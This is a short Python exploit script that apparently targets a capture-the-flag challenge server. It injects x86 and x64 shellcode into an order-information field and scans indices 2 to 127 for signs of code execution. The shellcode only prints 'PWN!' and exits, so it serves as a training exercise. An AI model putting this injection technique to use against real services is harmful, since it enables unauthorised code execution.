#!/usr/bin/env python3
import socket
import time

HOST = "challenges.ringzer0ctf.com"
PORT = 10235
SC64 = (
    b"\x6a\x01\x58\x6a\x01\x5f\x68\x50\x57\x4e\x21\x48\x89\xe6"
    b"\x6a\x04\x5a\x0f\x05\x6a\x3c\x58\x31\xff\x0f\x05"
)
SC32 = (
    b"\x31\xc0\xb0\x04\x31\xdb\x43\x68\x50\x57\x4e\x21\x89\xe1\xb2\x04\xcd\x80"
    b"\x31\xc0\xb0\x01\x31\xdb\xcd\x80"
)


def rec(sock, marker=None, timeout=2.0):
    sock.setblocking(False)
    out = b""
    end = time.time() + timeout
    while time.time() < end and (marker is None or marker not in out):
        try:
            d = sock.recv(8192)
            if not d:
                return out + b"[EOF]"
            out += d
        except BlockingIOError:
            time.sleep(0.003)
    sock.setblocking(True)
    return out


def test(idx, payload):
    with socket.create_connection((HOST, PORT), timeout=5) as s:
        rec(s, b"Your option:")
        s.sendall(b"3\n")
        rec(s, b"Order ID:")
        s.sendall(str(idx).encode() + b"\n")
        rec(s, b"Order information:")
        s.sendall(payload + b"\n")
        out1 = rec(s, b"Your option:")
        s.sendall(b"4\n")
        out2 = rec(s, None, 1.0)
        return out1 + out2


for arch, payload in [("x64", SC64), ("x86", SC32)]:
    print("ARCH", arch, flush=True)
    for idx in range(2, 128):
        try:
            out = test(idx, payload)
        except Exception as e:
            print(idx, "EXC", type(e).__name__, e, flush=True)
            continue
        interesting = b"PWN!" in out or b"Segmentation fault" in out or b"[EOF]" not in out
        if interesting:
            print(idx, out.decode("latin1", "replace").replace("\n", "\\n")[:300], flush=True)
